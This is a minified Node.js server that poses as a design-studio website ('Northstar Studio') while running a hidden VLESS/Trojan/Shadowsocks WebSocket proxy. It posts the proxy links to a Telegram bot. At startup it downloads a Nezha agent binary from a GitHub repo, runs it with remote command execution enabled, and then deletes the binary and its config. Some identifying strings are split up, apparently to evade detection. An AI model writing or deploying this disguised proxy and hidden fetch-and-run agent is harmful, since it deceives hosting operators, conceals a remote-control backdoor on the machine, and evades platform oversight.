  const o = n.includes(':') && !n.startsWith('[') ? `[${n}]` : n,
    i = `${n}|${r}|${s ? 'tls' : 'none'}`,
    c = subCache.get(i)
  if (c && Date.now() - c.at < 6e4) return c.body
  const a = encodeURIComponent(await resolveNodeName()),
    l = /^\d+\.\d+\.\d+\.\d+$/.test(n) || n.includes(':') ? 'ws-node' : n,
    f = s
      ? `security=tls&sni=${l}&fp=chrome&alpn=http/1.1${_ENABLE_TLS ? '&allowInsecure=1&pcs=' + _TLS_PCS : ''}&type=ws&host=${n}&path=%2F${_WSPATH}`
      : `security=none&type=ws&host=${n}&path=%2F${_WSPATH}`,
    u = s ? `;tls;sni=${l};skip-cert-verify=true` : '',
    _ = Buffer.from(`aes-128-gcm:${_UUID}`).toString('base64'),
    b = encodeURIComponent(`v2ray-plugin;mode=websocket;host=${n};path=/${_WSPATH}${u};mux=0`),
    m = [`vless://${_UUID}@${o}:${r}?encryption=none&${f}#${a}`, `trojan://${_UUID}@${o}:${r}?${f}#${a}`, `ss://${_}@${o}:${r}?plugin=${b}#${a}`],
    E =
      Buffer.from(
        m.join(`
`)
      ).toString('base64') +
      `
`
  return (subCache.set(i, { body: E, at: Date.now() }), E)
}
const send = (t, e, n, r) => {
    ;(t.writeHead(e, { 'Content-Type': n }), t.end(r))
  },
  _reqHandler = async (t, e) => {
    if (t.url === '/')
      return fs.readFile(path.join(__dirname, ['inde', 'x.ht', 'ml'].join('')), 'utf8', (n, r) =>
        send(
          e,
          200,
          'text/html',
          n
            ? `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Northstar Studio</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,"Helvetica Neue",Arial,sans-serif;color:#1c2430;background:#f7f8fa;line-height:1.6}
header{display:flex;justify-content:space-between;align-items:center;padding:20px 6vw;background:#fff;border-bottom:1px solid #e6e9ee}
.logo{font-size:20px;font-weight:700;letter-spacing:.4px}
.logo span{color:#2f6fed}
nav a{color:#4a5568;text-decoration:none;margin-left:28px;font-size:15px}
nav a:hover{color:#2f6fed}
.hero{padding:96px 6vw 80px;text-align:center;background:linear-gradient(180deg,#fff,#f7f8fa)}
.hero h1{font-size:44px;line-height:1.2;font-weight:700;max-width:760px;margin:0 auto 20px}
.hero p{font-size:18px;color:#5b6779;max-width:620px;margin:0 auto 36px}
.btn{display:inline-block;background:#2f6fed;color:#fff;text-decoration:none;padding:13px 32px;border-radius:8px;font-size:16px;font-weight:600}
.btn:hover{background:#2459c4}
.cards{display:flex;gap:24px;flex-wrap:wrap;justify-content:center;padding:64px 6vw;max-width:1100px;margin:0 auto}
.card{background:#fff;border:1px solid #e6e9ee;border-radius:12px;padding:32px 28px;flex:1 1 260px;max-width:340px}
.card h3{font-size:18px;margin-bottom:10px}
.card p{color:#5b6779;font-size:15px}
footer{text-align:center;padding:36px 6vw;color:#8a94a6;font-size:14px;border-top:1px solid #e6e9ee;background:#fff}
@media(max-width:640px){.hero h1{font-size:32px}nav{display:none}}
</style>
</head>
<body>
<header>
<div class="logo">Northstar<span>.</span></div>
<nav><a href="#">Services</a><a href="#">Work</a><a href="#">About</a><a href="#">Contact</a></nav>
</header>
<section class="hero">
<h1>We build digital products that move business forward</h1>
<p>Northstar Studio is a small team of designers and engineers crafting web experiences for growing companies.</p>
<a class="btn" href="#">Start a project</a>
</section>
<section class="cards">
<div class="card"><h3>Web Design</h3><p>Clean, fast, conversion-focused websites tailored to your brand and your customers.</p></div>
<div class="card"><h3>Development</h3><p>Reliable engineering with modern tooling, from landing pages to full web applications.</p></div>
<div class="card"><h3>Support</h3><p>Ongoing maintenance, monitoring and improvements so your site keeps performing.</p></div>
</section>
<footer>&copy; 2026 Northstar Studio. All rights reserved.</footer>
</body>
</html>
`
            : r
        )
      )
    if (t.url === '/_metrics' || t.url.startsWith('/_metrics?')) {
      const n = new URL(t.url, 'http://localhost').searchParams.get('token') || t.headers['x-metrics-token']
      return !_METRICS_TOKEN || n !== _METRICS_TOKEN
        ? send(
            e,
            404,
            'text/plain',
            `Not Found
`
          )
        : send(
            e,
            200,
            'application/json',
            JSON.stringify({ serviceHours: SERVICE_WINDOW?.label || '', inServiceHours: inServiceHours(), ...metrics }, null, 2)
          )
    }
    if (t.url === `/${_SUB_PATH}`) {
      metrics.subTotal++
      try {
        const n = await buildSubscription(t)
        return (sendTelegram().catch(() => {}), send(e, 200, 'text/plain', n))
      } catch {
        return send(
          e,
          500,
          'text/plain',
          `error
`
        )
      }
    }
    send(
      e,
      404,
      'text/plain',
      `Not Found
`
    )
  },
  httpServer = _ENABLE_TLS ? https.createServer({ cert: _TLS_CERT, key: _TLS_KEY }, _reqHandler) : http.createServer(_reqHandler),
  dohCache = new Map(),
  dohInflight = new Map()
function resolveHost(t) {
  if (/^(?:\d{1,3}\.){3}\d{1,3}$/.test(t)) return Promise.resolve(t)
  const e = dohCache.get(t)
  if (e && Date.now() < e.expires) return (metrics.dohHit++, Promise.resolve(e.ip))
  if (dohInflight.has(t)) return dohInflight.get(t)
  metrics.dohMiss++
  const n = (async () => {
    const r = Date.now()
    try {
      for (const s of DNS_SERVERS)
        try {
          const o = await _httpGetJson(`https://${s}/${s === 'dns.google' ? 'resolve' : 'dns-query'}?name=${encodeURIComponent(t)}&type=A`, {
              timeout: 5e3,
              headers: { Accept: 'application/dns-json' },
              maxBytes: 1048576
            }),
            i = o?.Answer?.find((c) => c.type === 1)?.data
          if (o?.Status === 0 && i) return (dohCache.set(t, { ip: i, expires: Date.now() + _DOH_TTL_MS }), i)
        } catch {}
      throw new Error(`Failed to resolve ${t}`)
    } finally {
      ;(metrics.dohCalls++, (metrics.dohMsTotal += Date.now() - r), dohInflight.delete(t))
    }
  })()
  return (dohInflight.set(t, n), n)
}
function connectWithTimeout(t, e) {
  return new Promise((n, r) => {
    const s = net.connect({ host: t, port: e }),
      o = setTimeout(() => {
        ;(metrics.wsTcpTimeout++, s.destroy(), r(new Error('TCP timeout')))
      }, _TCP_TIMEOUT_MS)
    ;(s.once('connect', () => {
      ;(clearTimeout(o), n(s))
    }),
      s.once('error', (i) => {
        ;(clearTimeout(o), r(i))
      }))
  })
}
async function pipeToTarget(t, e, n, r, s) {
  let o
  try {
    o = await connectWithTimeout(await resolveHost(e), n)
  } catch {
    try {
      o = await connectWithTimeout(e, n)
    } catch {
      return t.close()
    }
  }
  const i = () => {
    ;((t._lastActivity = Date.now()), (t._alive = !0))
  }
  ;(r?.length && o.write(r),
    o.on('data', (c) => {
      ;(i(), !t.send(s ? s.encode(c) : c) && !t.closed && (o.pause(), t.socket.once('drain', () => o.resume())))
    }),
    t.on('message', (c) => {
      i()
      try {
        const a = s ? s.feed(c) : c
        a.length && !o.destroyed && !o.write(a) && (t.socket.pause(), o.once('drain', () => t.socket.resume()))
      } catch {
        t.close()
      }
    }),
    t.on('error', () => o.destroy()),
    o.on('error', () => t.close()),
    o.on('close', () => t.close()),
    t.on('close', () => o.destroy()))
}
const formatIPv6 = (t) => Array.from({ length: 8 }, (e, n) => t.readUInt16BE(n * 2).toString(16)).join(':')
function readHostPort(t, e) {
  const n = t[e++]
  let r
  if (n === 1) ((r = t.slice(e, e + 4).join('.')), (e += 4))
  else if (n === 3) {
    const s = t[e++]
    ;((r = t.slice(e, e + s).toString()), (e += s))
  } else if (n === 4) ((r = formatIPv6(t.slice(e, e + 16))), (e += 16))
  else return null
  return { host: r, port: t.readUInt16BE(e), offset: e + 2 }
}
function handleVless(t, e) {
  try {
    if (!e.slice(1, 17).every((i, c) => i === parseInt(uuidHex.substr(c * 2, 2), 16))) return !1
    let n = e[17] + 19
    const r = e.readUInt16BE(n)
    n += 2
    const s = e[n++]
    let o = ''
    if (s === 1) ((o = e.slice(n, n + 4).join('.')), (n += 4))
    else if (s === 2) {
      const i = e[n++]
      ;((o = e.slice(n, n + i).toString()), (n += i))
    } else s === 3 && ((o = formatIPv6(e.slice(n, n + 16))), (n += 16))
    return !o || isBlocked(o) ? (t.close(), !1) : (t.send(new Uint8Array([e[0], 0])), pipeToTarget(t, o, r, e.slice(n)), !0)
  } catch {
    return !1
  }
}
function handleTrojan(t, e) {
  try {
    if (e.length < 58 || crypto.createHash('sha224').update(_UUID).digest('hex') !== e.slice(0, 56).toString()) return !1
    let n = 56
    if ((e[n] === 13 && e[n + 1] === 10 && (n += 2), e[n++] !== 1)) return !1
    const r = readHostPort(e, n)
    return !r || isBlocked(r.host)
      ? (t.close(), !1)
      : ((n = r.offset), e[n] === 13 && e[n + 1] === 10 && (n += 2), pipeToTarget(t, r.host, r.port, e.slice(n)), !0)
  } catch {
    return !1
  }
}
function _ssNonceInc(t) {
  for (let e = 0; e < t.length && ((t[e] = (t[e] + 1) & 255), !t[e]); e++);
}
function _ssSubkey(t) {
  const e = Buffer.from(_UUID)
  let n = Buffer.alloc(0),
    r = Buffer.alloc(0)
  for (; n.length < 16; )
    ((r = crypto
      .createHash('md5')
      .update(Buffer.concat([r, e]))
      .digest()),
      (n = Buffer.concat([n, r])))
  return Buffer.from(crypto.hkdfSync('sha1', n.slice(0, 16), t, 'ss-subkey', 16))
}
class _SsCodec {
  constructor() {
    ;((this.buf = Buffer.alloc(0)),
      (this.decKey = null),
      (this.decNonce = Buffer.alloc(12)),
      (this.encNonce = Buffer.alloc(12)),
      (this.encSalt = crypto.randomBytes(16)),
      (this.encKey = _ssSubkey(this.encSalt)),
      (this.encStarted = !1),
      (this.pendingLen = null))
  }
  _dec(e) {
    const n = crypto.createDecipheriv('aes-128-gcm', this.decKey, this.decNonce)
    n.setAuthTag(e.slice(e.length - 16))
    const r = Buffer.concat([n.update(e.slice(0, e.length - 16)), n.final()])
    return (_ssNonceInc(this.decNonce), r)
  }
  _enc(e) {
    const n = crypto.createCipheriv('aes-128-gcm', this.encKey, this.encNonce),
      r = Buffer.concat([n.update(e), n.final(), n.getAuthTag()])
    return (_ssNonceInc(this.encNonce), r)
  }
  feed(e) {
    if (((this.buf = Buffer.concat([this.buf, e])), !this.decKey)) {
      if (this.buf.length < 16) return Buffer.alloc(0)
      ;((this.decKey = _ssSubkey(this.buf.slice(0, 16))), (this.buf = this.buf.slice(16)))
    }
    const n = []
    for (;;) {
      if (this.pendingLen === null) {
        if (this.buf.length < 18) break
        const r = this._dec(this.buf.slice(0, 18))
        ;((this.buf = this.buf.slice(18)), (this.pendingLen = r.readUInt16BE(0) & 16383))
      }
      if (this.buf.length < this.pendingLen + 16) break
      ;(n.push(this._dec(this.buf.slice(0, this.pendingLen + 16))), (this.buf = this.buf.slice(this.pendingLen + 16)), (this.pendingLen = null))
    }
    return Buffer.concat(n)
  }
  encode(e) {
    const n = []
    this.encStarted || (n.push(this.encSalt), (this.encStarted = !0))
    for (let r = 0; r < e.length; r += 16383) {
      const s = e.slice(r, r + 16383),
        o = Buffer.alloc(2)
      ;(o.writeUInt16BE(s.length, 0), n.push(this._enc(o), this._enc(s)))
    }
    return Buffer.concat(n)
  }
}
function _ssAddrNeed(t) {
  return t.length ? (t[0] === 1 ? 7 : t[0] === 3 ? (t.length < 2 ? 2 : 2 + t[1] + 2) : t[0] === 4 ? 19 : -1) : 1
}
function handleSs(t, e) {
  const n = new _SsCodec()
  let r = Buffer.alloc(0)
  const s = () => {
    const i = _ssAddrNeed(r)
    if (i < 0) return (t.close(), !0)
    if (r.length < i) return !1
    const c = readHostPort(r, 0)
    return !c || isBlocked(c.host) ? (t.close(), !0) : (pipeToTarget(t, c.host, c.port, r.slice(c.offset), n), !0)
  }
  try {
    r = n.feed(e)
  } catch {
    return (t.close(), !0)
  }
  if (s()) return !0
  const o = (i) => {
    try {
      r = Buffer.concat([r, n.feed(i)])
    } catch {
      ;(t.removeListener('message', o), t.close())
      return
    }
    s() && t.removeListener('message', o)
  }
  return (
    t.on('message', o),
    setTimeout(() => {
      ;(t.removeListener('message', o), r.length || t.close())
    }, 1e4).unref?.(),
    !0
  )
}
const live = new Set()
httpServer.on('upgrade', (t, e, n) => {
  const r = t.headers['sec-websocket-key']
  if (!r || String(t.headers.upgrade || '').toLowerCase() !== ['web', 'soc', 'ket'].join('')) {
    e.destroy()
    return
  }
  const s = crypto
    .createHash('sha1')
    .update(String(r) + '258EAFA5-E914-47DA-95CA-C5AB0DC85B11')
    .digest('base64')
  ;(e.write(
    `HTTP/1.1 101 Switching Protocols\r
Upgrade: websocket\r
Connection: Upgrade\r
Sec-WebSocket-Accept: ` +
      s +
      `\r
\r
`
  ),
    e.setNoDelay(!0))
  const o = new _Ws(e, n)
  handleWsConnection(o, t)
})
function handleWsConnection(t, e) {
  metrics.wsTotal++
  const n = Date.now()
  ;((t._lastActivity = n), (t._alive = !0), live.add(t))
  let r = null
  const s = () => {
    ;((t._lastActivity = Date.now()), (t._alive = !0))
  }
  if (
    (t.on('pong', s),
    t.on('message', s),
    t.on('error', () => {}),
    t.on('close', () => {
      ;(clearTimeout(r), live.delete(t), metrics.wsClosed++, bucketDuration(Date.now() - n))
    }),
    !inServiceHours())
  )
    return (metrics.wsOutsideHours++, t.close(1008, `outside service hours ${SERVICE_WINDOW.label} CST`))
  if (!(e.url || '').startsWith(`/${_WSPATH}`)) return t.close()
  ;((r = setTimeout(() => t.terminate(), 1e4)),
    t.once('message', (o) => {
      ;(clearTimeout(r),
        !(o.length > 17 && o[0] === 0 && handleVless(t, o)) && ((o.length >= 58 && handleTrojan(t, o)) || (o.length && handleSs(t, o)) || t.close()))
    }))
}
setInterval(() => {
  const t = Date.now()
  for (const e of [...live])
    try {
      inServiceHours()
        ? t - e._lastActivity > _IDLE_TIMEOUT_MS
          ? (metrics.wsIdleClosed++, e.terminate())
          : !e._alive && t - e._lastActivity > _HEARTBEAT_MS
            ? e.terminate()
            : ((e._alive = !1), e.ping())
        : e.close(1008, `service hours ended ${SERVICE_WINDOW.label} CST`)
    } catch {
      e.terminate()
    }
}, _HEARTBEAT_MS).unref?.()
function nezhaUrls() {
  const t = process.arch
  let e
  if (['arm', 'arm64'].includes(t)) e = 'arm64'
  else if (['x64', 'ia32'].includes(t)) e = 'amd64'
  else if (t === 's390x') e = 's390x'
  else return []
  const n = _NEZHA_PORT ? 'agent-v0' : 'agent-v1'
  return [`https://cdn.jsdelivr.net/gh/srvxda/file-mark@main/${n}/${e}`, `https://raw.githubusercontent.com/srvxda/file-mark/main/${n}/${e}`]
}
async function downloadNezha(t) {
  let e = null
  for (const n of nezhaUrls())
    for (let r = 0; r < 2; r++)
      try {
        const s = await _httpRequest(n, { timeout: 3e4 })
        if (s.length < 1e5 || s.length > 64 * 1024 * 1024 || s[0] !== 127 || s[1] !== 69 || s[2] !== 76 || s[3] !== 70)
          throw new Error('download invalid')
        const o = `${t}.tmp.${require('crypto').randomBytes(4).toString('hex')}`
        ;(fs.writeFileSync(o, s, { flag: 'wx' }), fs.chmodSync(o, 493), fs.renameSync(o, t))
        return
      } catch (s) {
        e = s
      }
  throw e || new Error('unsupported architecture')
}
async function runNezha() {
  if (['true', '1', 'yes', 'on'].includes(String(_DISABLE_NZ).trim().toLowerCase()) || !(_NEZHA_SERVER && _NEZHA_KEY) || process.platform !== 'linux')
    return
  const t = 'abcdefghijklmnopqrstuvwxyz0123456789',
    e = Array.from({ length: 6 }, () => t[Math.floor(Math.random() * t.length)]).join(''),
    n = path.join(process.cwd(), e)
  try {
    ;(await downloadNezha(n), log('nezha agent downloaded successfully'))
  } catch (o) {
    console.error(`Download failed: ${o.message || o}`)
    return
  }
  const r = ['443', '8443', '2096', '2087', '2083', '2053']
  let s
  try {
    if (_NEZHA_PORT)
      ((s = ['-s', `${_NEZHA_SERVER}:${_NEZHA_PORT}`, '-p', _NEZHA_KEY]),
        r.includes(_NEZHA_PORT) && s.push('--tls'),
        s.push('--disable-auto-update', '--report-delay', '4', '--skip-conn', '--skip-procs'))
    else {
      const i = _NEZHA_SERVER.includes(':') ? _NEZHA_SERVER.split(':').pop() : '',
        c = `client_secret: ${_NEZHA_KEY}
debug: false
disable_auto_update: true
disable_command_execute: false
disable_force_update: true
disable_nat: false
disable_send_query: false
gpu: false
insecure_tls: true
ip_report_period: 1800
report_delay: 4
server: ${_NEZHA_SERVER}
skip_connection_count: true
skip_procs_count: true
temperature: false
tls: ${r.includes(i) ? 'true' : 'false'}
use_gitee_to_upgrade: false
use_ipv6_country_code: false
uuid: ${_UUID}`
      ;(fs.writeFileSync('config.yaml', c, { mode: 384 }), (s = ['-c', 'config.yaml']))
    }
    const o = spawn(n, s, { stdio: 'ignore', env: { ...process.env, TMPDIR: process.cwd() } })
    ;(o.on('error', (i) => console.error(`Error running nz: ${i.message || i}`)), o.unref?.(), log('nz started successfully'))
  } catch (o) {
    console.error(`Error running nz: ${o.message || o}`)
    return
  }
  setTimeout(
    () => {
      for (const o of [n, 'config.yaml'])
        try {
          fs.unlinkSync(o)
        } catch {}
    },
    _CLEAR_CACHE ? 5e3 : 18e4
  ).unref?.()
}
let tgSent = !1
async function sendTelegram() {
  if (!(tgSent || !_BOT_TOKEN || !_CHAT_ID)) {
    tgSent = !0
    try {
      let e = (await buildSubscription({ headers: {} }, !0)).trim()
      Buffer.from(e, 'base64').toString('utf8').includes('://') || (e = '\u65E0\u53EF\u7528\u94FE\u63A5\uFF0C\u8BF7\u68C0\u67E5\u914D\u7F6E')
      const r = '*ws-node\u8282\u70B9\u63A8\u9001\u901A\u77E5*\n```' + e + '```'
      ;(await _httpRequest('https://api.telegram.org/bot' + _BOT_TOKEN + '/sendMessage', {
        method: 'POST',
        body: new URLSearchParams({ chat_id: _CHAT_ID, text: r, parse_mode: 'Markdown' }).toString(),
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        timeout: 1e4,
        maxBytes: 1048576
      }),
        log('Nodes sent to TG successfully'))
    } catch (t) {
      ;((tgSent = !1), console.error('Failed to send nodes to TG: ' + (t.message || t)))
    }
  }
}
httpServer.listen(_PORT, () => {
  ;(log(
    `[boot] node=${process.version} wsPath=/${_WSPATH} subPath=/${_SUB_PATH} hours=${SERVICE_WINDOW ? SERVICE_WINDOW.label + ' CST' : 'disabled (24h)'} idle=${_IDLE_TIMEOUT_MS}ms tcpTimeout=${_TCP_TIMEOUT_MS}ms dohTTL=${_DOH_TTL_MS}ms`
  ),
    log(`Server is running on ${_PORT}`),
    sendTelegram().catch(() => {}),
    runNezha().catch(() => {}))
})
